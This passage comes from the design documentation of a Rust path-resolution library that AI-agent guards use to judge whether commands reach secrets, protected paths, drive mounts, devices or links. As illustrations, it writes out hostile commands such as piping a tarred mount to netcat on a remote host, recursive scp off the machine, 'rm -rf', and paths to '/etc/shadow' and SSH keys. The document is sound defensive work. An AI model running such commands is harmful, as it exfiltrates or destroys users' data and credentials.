  sets it on `Windows`, and on `Posix` when the caller passes it to
  `place_hidden`.

  The resolver matches a pattern part against every protected path, startup
  file and secret below the folder it starts in, and a line can hold
  thousands of patterns, each its own, so two cheaper steps come first, each
  giving what matching every reading gives (a test holds them to it for
  every short part of the characters that matter). A name is not matched
  when it lacks, in any case, a letter or digit of the part before its first
  `[` or backtick: each is a literal of every reading, an ASCII name holds no
  other character such a literal takes without case, and its short name
  holds only the name's own, `~`, `1` and `.`; a name that is not ASCII is
  always matched (the Kelvin sign is a `k`). And a part that is ASCII with
  no class and no backtick, against an ASCII name, is matched without case
  as bytes, which both readings of it come to, without building its tokens
  or a name in lower case for each name.
  On `Windows`, `*.*` as a last part is a catch-all like `*`. That is cmd's
  meaning; in PowerShell it needs a dot in the name, so taking it as every
  entry is the wider reading.
- A Windows **long path** is the drive or the share it names: `\\?\C:\x` is
  `C:\x`, and `\\?\UNC\server\share\x` is `\\server\share\x`, with either
  separator (`//?/C:/x`) and any case. A long path that names neither
  (`\\?\GLOBALROOT\...`, `\\?\Volume{...}\...`, `\\?\C:x`) is in a namespace
  of its own, a `Disk`, like everything below `\\.\`. The folders in `Paths` may be
  spelled as long paths too (a canonical path on Windows is): the prefix is
  read the same way.
- An **administrative share** is a disk, on any server: `C$`, directly or as
  a long path (`\\localhost\C$\Users\me`, `\\?\UNC\127.0.0.1\C$\Users\me`), is `C:\Users\me`, and `ADMIN$` is the Windows
  folder. The guard does no I/O and cannot know this machine's own name (nor
  the DNS names it answers to), so the share of any server may be this
  machine's disk, and a path past it is judged as that drive's path, as
  serious as the same path on this machine. It is a share as spelled too,
  which is outside, and the more serious place wins, so a key on it is the
  key and a path of the workspace through it is outside. `spelling::network`
  still calls it a share. A share that is not a disk's (`\\server\data`,
  `\\server\CC$`, `IPC$`) is only a share. A share the caller's own paths
  are on (a workspace at `\\box\C$\work`) is the caller's own: its paths are
  kept as spelled, a path of the workspace through it is inside and the same
  path on the drive is not, and only a path of it that is not the
  workspace's is also read as the disk. `on_foreign_disk_share` says, for a
  guard, that a path is spelled from any other administrative share, whose
  place on the disk is never the caller's own where the share is.
- Devices are told by their spelling. On POSIX the path's `.` and `..` are
  applied first, then the name must be exactly one of `/dev/null`,
  `/dev/stdout`, `/dev/stderr`, `/dev/tty`, `/dev/zero`, `/dev/random`,
  `/dev/urandom`, `/dev/fd/<digits>` (and nothing else under `/dev/fd`), or a
  disk under `/dev`. A name followed by `/` or `/.` is no device, since
  descriptor 3 could be a folder; for the same reason a spelling with any
  part after `stdin`, `stdout` or `stderr` (links to the descriptors) is
  none. Nor is a spelling that goes on past `/dev/fd` with anything but one
  final number: on Linux `/dev/fd` is a link to `/proc/self/fd`, so
  `/dev/fd/..` is `/proc/self`, and on a Mac a descriptor may be a folder.
  Such a path is judged both where its spelling lands, `..` applied and a
  device read again (`/dev/fd/../../dev/sda` is a disk,
  `/dev/fd/../../Users/me` the home directory), and as `Unknown`, and the
  more serious place wins: `/dev/fd/../null` and
  `/dev/fd/../cwd/../stdout` are `Unknown`. A wildcard part with
  more parts after it is no device either, since it can match `stdout` and be
  a folder (`/dev/std*/../null` and `/dev/*/../null` land beside it). On Windows, `/dev`
  is a real folder on the current drive, so only the plain `/`-separated
  spellings above count, never normalised (`/dev\null` and `/dev/./null` are
  files), plus the names Windows keeps for a device in every folder (`NUL`,
  `CON`, `AUX`, `PRN`, `COM1` to `COM9`, `LPT1` to `LPT9`, and `¹`, `²`, `³`
  for the digit; in any case, with or without a closing `:`; `COM10` and
  `AUX.txt` are files) and `\\.\`. The same names in the `\\.\` namespace
  are the same devices (`\\.\NUL` is the null device); the namespace is a
  root that `..` cannot leave, so everything else spelled below it is a disk
  (`\\.\PhysicalDrive0`, `\\.\NUL\x`). A text with a
  `{` can expand to paths it does not show, so it is never a device; the
  shell guard checks for a brace list before it asks whether a path is a
  device.
- Nothing reads the file system. A symlink is judged by its own name, and a
  POSIX spelling of another system's drive as a folder of this machine's,
  unless the caller names the link or the mount (below).

Core never answers `Registry` or `Session`. A path spelled out as text is a file path. A
guard that reads the syntax around it says when a path is not one. Core
answers `Unknown` for the Windows spellings it cannot read to a name, listed
under "What core judges", for a path through more links than any system
follows or through a link it cannot place, and for a path whose walk goes
past the work a resolver may spend (below).

### Drive mounts

A path is placed by how it is spelled, and one thing changes where a
spelling lands that only the machine can say: a drive another system's
spelling shows as a folder (WSL's `/mnt/c` is `C:\`). Core reads no disk;
the caller can, and names the folder drives are mounted in
(`drive_mounts`) and, on WSL, the Windows home (`windows_home`).

**What a mount and a home look like.** A mount is an absolute POSIX path,
from `/`; its empty and `.` parts are dropped and each `..` applied, so
`//mnt/./` is `/mnt`. Any other spelling (empty, relative such as `mnt`,
from `~`, a Windows path such as `C:\mnt`) names no mount, as a `Secret`
that names nothing is none. A Windows home is spelled from a drive
(`C:\Users\me`), or through a mount the caller names (`/mnt/c/Users/me`);
any other spelling (`Users\me`, or `/mnt/c/Users/me` with no mount named)
names no Windows home.

**Which spelling of `Paths`.** The Git Bash spelling of `Paths` is for the
lines a POSIX shell runs (the shell guard with `Shell::Posix`): a Git Bash
or MSYS2 caller spells those directories as Git Bash does
(`Paths::new("/c/Users/me/dev/repo", "/c/Users/me",
["/c/Users/me/dev/repo"])`) and names the mount `/`; then a Git Bash path to
the workspace is the workspace, and the drive's keys, home directory and
system folders are what they are on Windows (the doctest of
`Paths::with_drive_mounts`, and the `gitbash_spelled` cases). The file,
script and URL guards, and PowerShell and cmd lines, take Windows paths:
for them the caller keeps a `Paths` spelled the Windows way
(`C:\Users\me\dev\repo`). A POSIX line judged on that one is also judged
as spelled, where `/c/Users/me/dev/repo` is `C:\c\Users\...`, beyond the
workspace: `cd /c/Users/me/dev/repo && rm -rf build` stays a delete beyond
it, and `effect_paths` lists the Windows reading. On WSL the working directory and the workspace are spelled alike:
a workspace spelled `C:\Users\me\repo` is not, as spelled, that of a working
directory spelled `/mnt/c/Users/me/repo`, so a change there stays beyond it.

**Naming one never makes an answer less serious.** Every guard judges its
input on the `Paths` it is given and on `Paths::as_spelled` (the same
without mounts or a Windows home), and keeps every finding of both: a path
that is a finding as it is spelled is one with any mount named. That is
the guards' doing, not the resolver's: `Resolver::place` answers where a
path lands on the directories it is given, so through the mount
`/mnt/c/Windows/Temp/x` is the drive's temporary folder (`Temp`). A caller
of core's resolver that wants the guards' answer asks it of
`Paths::as_spelled` too and keeps the more serious place, as the guards do;
then `/mnt/c/Windows/Temp/x` is still beyond the workspace, a folder of
this machine's as spelled, and the mount only adds what the drive's path is
(a key, a system folder). In core:

- **The walk.** Below a mount's folder, a folder of one letter, in either
  case, is that drive, and a `..` above the drive's root is the mount's
  folder again (`/mnt/c/../../etc/shadow` is `/etc/shadow`). On a POSIX
  machine every POSIX path is read so, the working directory's, the home
  directory's and each workspace folder's included. On Windows a POSIX path
  written from `/` is (a POSIX shell's line, as Git Bash runs it), from the
  root of the working directory's drive; a relative POSIX path that climbs
  above its drive's root is also read from each mount's folder there, where
  a letter is a drive again (`../../../../../c` from `C:\Users\me\dev\repo`
  is `C:\` to Git Bash, where a Windows program reads `C:\c`: both are
  places the path may land). A Windows spelling is never read through a
  mount. Where one mount's folder is below another's (`/mnt` and
  `/mnt/c`), a folder of one letter in the first is its drive and the way
  to the second, and each is read. Of two readings that weigh the same, a
  disk's root a mount reaches is the answer (`/mnt/c/d` is `D:` there, and
  `/mnt/*` picks the drives).
- **A pattern** is cut, as always, at its first wildcard part. A wildcard
  part that can pick a drive under a mount (`/mnt/*/Users/me/.ssh/id_rsa`)
  is also read as each drive core knows of, `C:` and the Windows home's,
  with the rest of the pattern there, for `place`, `picks_secret`,
  `holds_protected` and `reaches_secret`; a part on the way to the mount's
  folder is matched against its name, and `**` against any number of names.
- **A folder that is, or holds, a mount's folder** holds each drive in
  it, a workspace folder included (`.` in a workspace with a mount in it):
  to `place`, which answers the root of a disk for it (so a guard reads,
  sends, deletes or writes it whole as it does `/mnt/c`: `grep -r x /mnt`,
  `scp -r /mnt host:`, `tar czf - /mnt | nc host 80`, `rm -rf /mnt`), and to
  `reaches_secret` (`grep -r x /mnt` reads `C:\Users`). A workspace that
  holds one is not clear (`cwd_is_clear`): a plain name there may be a
  drive.
- **The Windows side of a POSIX machine** (WSL) is judged as a Windows
  machine judges it once the caller names a mount or the Windows home: the
  system's own secrets, system folders and `Windows\Temp` are on the
  Windows home's drive, or `C:` without one, and every folder under that
  drive's `Users` and `C:\Users` is a user's home. The Windows home the
  caller names is a home directory too (`Home`), with its keys, startup
  files and temporary folder. Without it, no folder there is the user's own
  home: a write to `/mnt/c/Users/me` is `Outside`.
- **Each named directory by both names.** The home directory, each
  workspace folder, each protected path and each secret the caller names is
  compared both as spelled and where it lands, so a workspace spelled
  `/mnt/c/Users/me/repo` holds `C:\Users\me\repo\src` and
  `/mnt/c/Users/me/repo/src` alike.
- **What is handed back stays spelled.** `absolute` and `opened` say how a
  path is spelled, as before; `workspace_of` gives the workspace folder as
  the caller spelled it; `key` is where the path lands.

**The work.** The mounts' folders are a tree of names, built with the
resolver, so a part of a path is one lookup in it, whatever the number of
mounts. One resolver has one budget of counted work, `MOST_WORK`
(1,048,576): each part a walk through a mount reads, and each name a
pattern is matched against on the way to a drive. Past it, the walk is
`Unknown`, and the most serious of a path's places is the answer.
`tests/mount_work.rs` holds the budget to the number it writes down, the
work of a path to the same count whatever the number of mounts named, a
path through a mount to one lookup for each part, and a pattern that would
match thousands of mounts' folders six hundred times over to the budget.

Without a mount or a Windows home named, nothing of this runs, and every
answer is what it was. The cases are in `tests/cases/drives.cases`.

**Limits.** A Windows home on a share (`\\server\share\me`) is a home
directory as Windows spells it, and no drive through a mount reaches it
(the drives read are `C:` and a Windows home's own drive). A mount is
looked up by its folder as the caller spells it and where it lands as
spelled: on a Mac, a mount spelled `/Volumes/x` is not found through
`/System/Volumes/Data/Volumes/x`.

### Links

A link is a name the system follows to another place, which only the disk
can say. Core reads no disk; the caller can, and names the links it found
in `Paths` (`links`). **Naming one never makes an answer less serious**:
every guard judges its input on the `Paths` it is given and on each of
`Paths::also_judged_on` (without links or mounts, and without links but with
the mounts), and keeps every finding of each. In core, every place a path
may land is read, and the most serious wins:

- **Each walk.** A path is walked part by part from its root. A link is
  replaced, where the path reaches it, by its target, whose parts are walked
  next; a relative target is read from the folder the link is in. A `..`
  after a link is read three ways, because the guard does not know which a
  program does: as the system climbs it, from where the link points (what
  `open` does, and a shell's `cd -P`); with every `..` applied to the text
  first (as Windows applies it, and a shell's `cd` goes); and, for each `..`
  after the first link, with the `..` before it applied to the text and the
  rest walked (a `cd` the shell went to by the text, then a path the system
  opened from there: `cd p/lnk/../.. && cat p/lnk/../id_rsa` reads
  `p/lnk/../id_rsa` from the workspace, through the link). The working
  directory is walked the same way, so one that is itself through a link
  (`repo/p/lnk`) climbs from where the link points too. Through a drive
  mount, the walk reads a drive as `Drive mounts` says, and a mount's folder
  is also where it lands through the links (`/mnt` a link to `/media`
  mounts the drives at `/media` too).
- **Each name.** The path as it reads at each link it goes through, the
  rest applied by its spelling, is a name of the same file, and so is the
  name each link that lands at or above where it lands lends it
  (`dotfiles/ssh/id_rsa` is `~/.ssh/id_rsa` when `~/.ssh` is a link to
  `dotfiles/ssh`). A name a link lends counts only for what it means by
  itself: a key or another sensitive place, a protected path, a file that
  runs on its own, the repository's history. It never makes a path beyond
  the workspace, a system folder or a share: with `~/current` a link to the
  workspace, the workspace's own files stay the agent's.
- **A path that ends at a link** is also judged as the link itself, where
  it is: a read or a write opens what the link points to, a delete or a
  rename acts on the link.
- **A pattern** is cut, as always, at its first wildcard part, and the
  folder before it lands through the links. A wildcard part that can pick a
  link below that folder (or a drive under a mount) is also read through it,
  its parts matched to the link's names one for one and `**` to any number
  of them; what is left of the pattern is read again for the links below
  where it lands. Once a link's name holds a wildcard character (`[x]`,
  `a*b`, `{a,b}`), a pattern is also read as the path its text spells.
- **A folder that holds a link** holds what the link lands on only for a
  tool that follows the links it meets: `linked_holder` says what (a key, a
  protected path, the home directory or a folder holding it, the root of a
  disk, a place only known when it runs, or a place that, read all the way
  down, reaches a key), and a guard asks it for such a tool only (`grep -R`,
  `find -L`, `cp -L`, `rsync -L`, `-k` and `-K`, `tar -h`, `scp -r`, `zip
  -r`, `chown -RL`, `shutil.copytree`, and `cp -r`, which follows them on
  macOS and the BSDs and is read so on every POSIX line, a false alarm for
  GNU's). `place_name`, which a guard asks of what acts on the name itself
  (POSIX `rm`, `unlink` and `mv`, cmd's `rd`, and the script guard's
  deletes and moves), reads a path that ends at a link as the link, and
  the links a pattern can pick as names. `place`, `holds_protected` and `reaches_secret` read
  the links below a folder as links: `rm -rf .venv` with a link inside it to
  `/usr/bin/python3` deletes the link, not the system folder.
- **The workspace** is the workspace by both names when a workspace folder
  is itself a link, and a working directory in a workspace with a link in
  it, or one a link lands in or above (through other links or not: a stow
  layout, `~/.config` a link to the `dotfiles/config` the workspace is in),
  is not one whose plain names are all the agent's (`cwd_is_clear`).

**What cannot be placed.** A path through more links than any system
follows (Windows follows 63, the most of any; Linux 40, macOS 32), through a
link that cannot be read (`Link::unknown`, an empty target, a target longer
than the 4,096 bytes any system keeps, a volume or a device name, a drive's
own working directory, a link named twice with two targets), through a link
the build could not place, or past the work one resolver may spend, is
`Unknown`: never a place. `Resolver::lost` says so, and a guard that lets a
read of an unknown place through says such a read is not safe.

**The tree.** The links are a tree of names, so a part of a path is one
lookup in it, whatever the number of links. It is built once (see `Links`
above), in rounds: each round places every link from the tree of the round
before, all at once, so the answer is the same in every order of the list;
a link named below another is placed one level deeper each round
(`MOST_ROUNDS`, 8, places nine levels of nesting), and a link still moving
after the last is lost where it is named and where it would go next. What
each folder holds through the links at or below it is worked out in the
same build, for `linked_holder`, so asking it costs a lookup for each part
of a path; a link that lands somewhere harmless and reaches no key costs
nothing there, and a pattern that can pick it does not read through it
again (`cat node_modules/*/package.json` over a package manager's links
into its store costs the match alone). The build has a budget of counted
work of its own, `MOST_BUILD` (33,554,432), and holds at most `MOST_LINKS`
(262,144) links, of at most `MOST_LINK_PARTS` (1,048,576) parts of their
names and targets in all, a part counting once more for each 64 bytes in
it, counted as the list is read: past any, no link is held, and every path
is only known when it runs, whatever the order of the list. The work bounds
the time of a build, and the parts what it keeps: the tree and the lent
names grow with the parts, not the links (links 60 folders deep, each in
folders of its own, kept 17 KB each). The tree keeps about 1.1 KB for each
package manager's link (`node_modules/pkg` to its store, six parts and a
target of four); its build takes about 3 KB and 7 to 10 microseconds for
each, in time linear in the parts. At the bound, 104,000 such links take
0.75 seconds and 285 MB at the most while it runs; the dearest
measured, links 60 folders deep in folders of their own, is 1 second and
440 MB (265 MB kept), where 262,144 of them took 13 seconds and 9 GB
before the bound. A caller that starts a process for each tool call builds
it on every call.

**Names.** A link's name compares as the system it is on compares names:
without case on Windows (a drive or a share), by its 8.3 short name there
too (`MYSECR~1` for `mysecretkeys`), and on a Mac (by the widest fold and in
either canonical spelling, and through the Mac's own links,
`/System/Volumes/Data` and both sides of `/tmp` and `/private/tmp`); with
case elsewhere. A volume set the other way (a case-sensitive one on a Mac, a
case-insensitive folder on Linux) is not known to the guard: a caller with
one names the link by the spelling the paths will use, or by each. On a
machine with drive mounts, a link on a drive is also under each mount's
folder, and one under a mount's folder also on the drive.

`tests/link_work.rs` holds each bound to the number it writes down (the
call's budget, the 63 links, the 4,096 bytes, the build's budget, the most
links and the rounds), the work of a path to the same count whatever the
number of links named, a long honest list to the same answers in any order,
a list past the build's budget or the most links to no link held in any
order, and links nested deeper than the rounds to a path only known when it
runs, in any order. Without a link named, nothing of this runs, and every
answer is what it was. The cases are in `tests/cases/resolved_links.cases`.

### What the guard keeps

A guard keeps everything that depends on the syntax of its input. The shell
guard keeps these:

- Its `Arg` type, which says whether an argument's value is known.
- `~` and `~user`: it hands core `Home` for the first; for the second, in a
  POSIX shell, it hands core each folder a system may keep that home in
  (`/home/user`, `/Users/user`, and `/root` and `/var/root` for `root`; on
  Windows `C:\Users\user`) and answers where the most serious of them lands,
  a path beyond the workspace at the least. Any other shell answers `Unknown`.
- `$HOME`, `%USERPROFILE%` and `$env:TEMP`: it turns each into the place it
  names before it asks, unless the line sets that variable.
- PowerShell's provider paths and drives, such as `HKLM:` and
  `FileSystem::C:\x`. A registry drive is `Registry`; `Env:` and `Variable:`
  (and their providers, `Environment::x`, `Variable::x`) are `Session`;
  `Temp:` is the user's temporary folder; a drive the line makes with
  `New-PSDrive` is `Registry` for a registry one and `Unknown` for any other;
  any other drive is `Outside`.
- `$null`, and brace lists such as `{~,x}`, which are `Unknown`.
- `within`, which joins a path to the folder an earlier `cd` moved to.
- `listed`, which says what a listing hands on to the next command: a pattern
  as written, so it is judged as a delete of it would be.

The file guard keeps less: a file API takes one literal path, so it answers
`Unreadable` for a wildcard, a variable and `~user` itself, and hands core
`Home` for a `~` at the start (and the literal reading of the same text as
well).

The seam is the text of a path. Above it is everything the input's syntax
decides. Below it is only how a path is spelled on a system.

### The spelling helpers

Some guards need to take a path's spelling apart before they hand it to the
resolver. Those helpers are in the `spelling` module, not at the crate root,
and are for guard crates, not callers: `parts` (the parts of a relative path,
dots applied), `device` (the device a path names) and the `glob` module
(`has_wildcard`, `matches`, `matches_ignoring_case`, `matches_in_any_case`
(a name that may be stored in other cases, each case compared with case),
`reaches_git`,
`can_match_git_entry`, `can_match_git_entry_powershell`,
`can_match_git_entry_ignoring_case`, `path_can_reach_git_entry` (whether a
pattern matched against a whole path, as `find -path` matches, can reach the
names `.git` holds below it, or spells `.git` with plain characters and goes
on past it), `path_reach_work` (a bound on the work of that question, for a
guard that asks it of many folders), `can_match_git_short_name`,
`can_match_git_folder`, and `shape` with its `Shape`, which is
`#[non_exhaustive]`), `network` (whether a text names a place on another
machine: a share, spelled with two separators or as a long path or device path;
`false` on `Posix`) and `verbatim` (what follows a `\\?\` prefix, either
separator).

These questions are `Resolver` methods, since a guard needs them resolved: the
path made absolute, with the working directory and `~` applied.

- `kernel(path, flavour)` is `Some(words)` for what a POSIX kernel serves that
  is a file only by name: anything under `/dev` that is not `null`, `zero`,
  `random`, `urandom`, `tty`, `stdin`, `stdout`, `stderr` or descriptors 0 to
  2, and anything under `/proc` that is not one of the machine's own facts
  (`cpuinfo`, `meminfo`, `version`, `loadavg`, `uptime`, `filesystems`): a
  process's environment, memory, command line and maps, and `root` and `cwd`,
  which lead to any file. It is a whitelist of what is safe, never a list of
  what is not. It answers `None` on Windows, where the device namespace is a
  `Disk`. It does not change `place`, so the shell guard's verdicts stay
  what they were.
- `places(path, flavour, hidden)` is every place a path can land: as written,
  then as each other reading of a POSIX part that can match `..` puts it. `place`
  is the most serious of them. A guard that asks another question of the places
  (is it the home directory?) asks of each.
- `picks_secret(path, flavour, hidden)` is `Some(words)` for a pattern that can
  name a key or a credential: `~/.s*/id_rsa` picks `~/.ssh/id_rsa`,
  `/etc/sh*dow` the system's password hashes, `/home/*/.ssh` any user's keys,
  `~/.*` every dot file in the home directory, the secret ones among them. It
  reads a pattern as `place` does, by the folder before its first wildcard part
  and what its parts can match below, one part against one name, as for a
  protected path; a part matches a name as `glob::matches` says, `hidden`
  included, and a pattern that stops at a folder holding a secret picks no
  secret, since it reads that folder's name. Only a `Secret` place counts: a
  startup file or the history is not one. A secret the caller names counts,
  its words first, and only a named folder has something below its name. A POSIX part that can match `..`
  (`.*`, `.?`, `.[.]`) is also read as `.` and `..`, here and in `place`, where
  the most serious reading wins; a reading with no wildcard left
  (`.*/.*/.ssh/id_rsa` from `~/work/repo` is `../../.ssh/id_rsa`) that is a key
  under a protected folder is `Protected` to `place`, and is picked as
  `named_secret` reads it, so protecting `~/.ssh` hides no key from a pattern
  that climbs to it. It is `None` for a path with no
  wildcard (that is `place`'s) and for one known only when it runs. It does not
  change `place`, so the shell guard's verdicts for deleting and writing stay
  what they were.
- `holds_protected(path, flavour, hidden)` is `Some(words)`, the caller's
  words, for a protected path that a program can reach when it changes files
  below `path` that the input does not name: the files a search finds there,
  the ones a patch or an archive names, what a recursive copy brings. That is
  a protected path `path` is, is under, or holds, whatever else `path` is:
  the workspace itself, a temporary folder and the home directory included,
  where `place` answers only that, since a delete of the workspace is a
  delete of the workspace whatever it holds. A pattern holds one when it can
  pick it or a folder that holds it, or go below a protected folder, as for
  `place`. It is `None` for a device and a path known only when it runs. It
  does not change `place`: a guard asks it of a folder whose files it cannot
  name, and what to say where the folder is already risky is the guard's.
- `holds_protected_picked(path, flavour, hidden, acts_on)` is
  `holds_protected` for the files a search picks by name below `path`
  (`find -delete`, which removes a file or an empty folder and never what a
  folder holds): a protected file below `path`, not `path` itself, whose
  last name `acts_on` says the search never acts on is not counted. A
  protected folder is counted whatever its name, since what it holds may
  have any name, and so is a file with a Windows root, which a pattern may
  also pick by its short name. What the search acts on is the guard's to
  read.
- `any_protected()` is the words of the first protected path, for a folder
  only known when it runs, which may hold any of them; `None` when nothing
  is protected.
- `named_secret(path, flavour)` is `Some(words)`, the caller's, for a secret
  it named that `path` is or is under, whatever `place` answers: `place`
  answers `Protected` for a path also protected, and a guard that judges a
  read asks this there (see above). The path is read literally, a wildcard
  being a character of its name (what a pattern can pick is
  `picks_secret`'s). The shell guard also asks it first for a file sent off
  the machine, so a named file is sent in the caller's words where the guard
  has words of its own for its name (`an .env file`). Under a path the
  caller protects, a key or a credential of core's own (`~/.ssh/id_rsa`
  with `~/.ssh` protected) is `Protected` to `place` too, and this gives
  core's words for it (`your SSH keys`), so protecting a key's folder never
  hides a read of the key. It is `None` for a path no secret was named at
  and that is no such key, a device and a path known only when it runs.
- `named_secret_in_unknown_folder(rest, flavour, hidden)` is `Some(words)`
  for a secret the caller named that `rest`, a relative path written from a
  folder only known when it runs (after `cd "$x"`), can name wherever that
  folder is: `rest` spells, or as a pattern can pick, the named path's last
  names part for part (`token.json` and `deploy/token.json` for
  `.../deploy/token.json`), and goes below them only for a named folder
  (`keys/signing.pem`). A name that does not spell the named path's own last
  name (`signing.pem` alone, for a folder `keys`) is not counted, since the
  folder would have to be that one. `.` and `..` are applied first, and a
  `..` above the first name is dropped (it climbs to another folder only
  known when it runs). `None` for a path with a root, a drive or a `~`.
- `named_protected(path, flavour)` is `Some(words)` for a protected path
  that `path`, read literally as `named_secret` reads it, is or is under: a
  file API's one literal path `app/[id]/x.json` is the protected file of
  that name, which `place` reads as a pattern.
- `cwd_is_clear_but_for_named()` is `cwd_is_clear` with no secret named:
  whether the secrets the caller names are the only ones a plain path from
  the working directory can be, so a guard can look such a path up among
  them alone.
- `workspace_of(path, flavour)` is the workspace folder `path` is in, or is,
  the deepest when folders nest, as an absolute path: the top of the work
  tree a program such as `git am` changes wherever below it it runs. It is
  `None` for a path in no workspace folder, a device, a wildcard, and a path
  on another drive's own working directory.
- `cwd_is_clear()` says whether a path written from the working directory, with
  no `..`, `~`, drive or variable in it, can only land in the agent's own
  workspace: the working directory is in a workspace folder that holds no key,
  startup file, other sensitive place or secret the caller names (and is under
  none), and is not under `/dev` or `/proc`.
  Such a path is not a secret, so a guard that asks about every operand of every
  program (the shell guard's rule about reading a key) skips resolving it.
- `git(path, flavour)` is `Some(words)` for a path in a git repository's own
  folder at any depth, `vendor/x/.git/hooks/pre-commit` and not only the
  workspace's `.git`: `a git hook, which runs code` for `hooks`, and `the
  repository's history` for the rest. `place` still reads only the
  workspace's own `.git`, so the shell guard's verdicts are unchanged.
- `startup(path, flavour, hidden)` is `Some(words)` (`a file a tool runs on
  its own`) for a write to a workspace's own file on the list under "What core
  judges", at any depth, and for a pattern that can pick one: the pattern's
  parts are matched against the place's names, from above it (`*/Jenkinsfile`,
  `**/.envrc`, `*.yml` for `lefthook.yml`) or from where its folder ends
  (`.vscode/*.json`, `.github/workflows/*`, `.husky/pre-*`); one made of
  nothing but `*` and `?` that starts above the place (`src/*`) names none,
  and a wildcard matches a leading dot where `hidden` says so (always on
  Windows), the pattern that can pick `.git` being the repository's history
  already. It is `None` for every path that `place` does not call `Inside`,
  so what is beyond the workspace, the history, a protected path or a key is
  never changed by it. `startup_below` is the same for a write that can
  replace anything below the path (a recursive copy): a path that ends in the
  first names of a place also counts (`.github` holds `.github/workflows`,
  `.vscode` holds `.vscode/tasks.json`), but a workspace folder or any other
  folder, which can hold one that a name cannot tell, does not. Both are
  spelling alone, like everything here.
- `reaches_secret(path, flavour, hidden, deep)` says whether reading what a
  path names can reach a secret (`Sensitivity::Secret`, core's own or one the
  caller names) below it, which `place`
  does not say: `place` says what the path itself is, and a folder or a pattern
  holds or picks more. With `deep` the path is read with everything below it (a
  recursive search, a listing), so a folder that holds a secret, another user's
  home, or a pattern that picks a folder holding one, reaches it; without it
  only a pattern that picks the secret itself, or goes below it, does. A
  pattern is read as the shell reads it, `hidden` being a shell whose wildcards
  match a leading dot (Windows ones always do). A path known only when it runs
  may reach any, so it does. It does not change `place`.
- `absolute(path, flavour)` is the absolute path a spelling names, as spelled:
  `~` and `..` applied and the working directory put in front of a relative
  path, the links and the case left alone, a Windows long path written as the
  plain path it names. It is `None` for what is not one place on a disk: a
  device, or a path on another drive's own working directory. A wildcard is not
  read; the caller says the folder a pattern expands in.
- `opened(path, flavour)` is the absolute path the system opens when it is
  handed the spelling: `absolute` with every `..` kept where it was written
  (`~` expanded, `.` dropped, the working directory put in front of a relative
  path). The system applies a `..` after it has followed the link before it, so
  `link/../x` is the parent of what `link` points to, not the folder `link` is
  in; `absolute` applies it by spelling, which is how the guard judges, and
  `opened` leaves it to a caller that can look at the disk. A `..` with nothing
  above it (`/..`) is dropped, as the system does. It is `None` in the same
  cases as `absolute`.
- `lost(path, flavour)` says a path goes through more links than any system
  follows, through a link that cannot be read or placed, or past the work
  one resolver may spend (see [Links](#links)); a guard that lets a read of
  an unknown place through does not let this one.
- `lands_on_share(path, flavour)` says a link the caller named takes a path
  to another machine, where the path lands (never a name a link lends it),
  which its spelling does not show; a guard reports it as it reports a share
  spelled out.
- `linked_holder(path, flavour)` is the words of what a named link at or
  below a folder lands on, for a tool that follows the links it meets (see
  [Links](#links)).
- `through_link(path, flavour)` says a path read literally goes through a
  named link, so a file API's path with a bracket that spells a link's name
  is one path; `wild_links()` says a link's name holds a wildcard or a
  brace, so a word that spells one is that name.
The root holds only `Paths`, the verdict types, `Place`, and the resolver with
its `Flavour` and `Spelling`.

## The test kit

The `testing` module is behind the `__testing` cargo feature. A guard takes it
as a dev-dependency:

```toml
[dev-dependencies]
milo-guards-core = { workspace = true, features = ["__testing"] }
```

It has three sample `Paths`, built with `Paths::new`: `posix()`, `macos()` and
`windows()`, each with the workspace in the user's folder.

It has `check(safe, risky, judge)`. `safe` is a list of inputs that must come
back safe. `risky` is a list of inputs each with the rule it must break.
`judge` is a closure that runs the guard. `check` runs every row and names all
the wrong ones at once, so one failing run shows everything to fix. It is
generic over the rule and the judge, so every guard tests the same way.

And it has `rules(input, judge)`, the rules an input breaks, in order, for a
test that wants to assert more than one.

A guard wraps `check` in a small helper that fixes the judge, for the tests
that are not plain cases; a plain case goes in a case file
([CONTRIBUTING.md](../../CONTRIBUTING.md#case-files)).

## Tests

Core's own tests hold the path model to its cases, in case files in
`crates/core/tests/cases`, each checked by the test file of its name:
`sensitive.cases` (`place`, `kernel`, `git` and `network`: the kinds of a
sensitive place, case, short names, other users' homes, long paths,
drive-relative paths and a Mac's links), `startup.cases` (`startup`,
`startup_below` and what a write into one is), `picks.cases`
(`picks_secret`), `holds_protected.cases`, `reaches_secret.cases`,
`named_secrets.cases` (the secrets a caller names: `place`, `picks_secret`,
`reaches_secret` and `named_secret`, a path both protected and secret, and
the same paths with none named), `drives.cases` (WSL's, Git Bash's and
Cygwin's mounts, with and without the mount and the Windows home),
`resolved_links.cases` (the links a caller names: a link to a folder and to
a file, below a link and to a link, a `..` after a link and a `cd` before
one, a loop, a link at a mount's folder and into the workspace, case, a
pattern, what a folder holds through them),
`absolute.cases` and `opened.cases`. A case asks the `Resolver` one or more
questions of one path, on one machine, and gives each answer. What is made
in a loop or asks the API itself stays in Rust: the folds NTFS does not make and the flavour in
`sensitive.rs`, that applying the `..` of what is opened gives the
absolute path in `opened.rs`, and in `named_secrets.rs` that each
`with_secrets` adds, that none named changes nothing and when the working
directory is clear; in `mount_work.rs` the work of the walk through the
mounts, held to a count; in `resolved_links.rs` that each `with_links`
adds and what is handed back spelled; and in `link_work.rs` the work and
the bounds of the links, held to counts. `resolved_links.cases` asks
`linked` (`linked_holder`) and `lost` too. `tests/cases.rs` tests the shared reading of
the format and core's runner (`tests/common/runner.rs`), and dumps every
case.
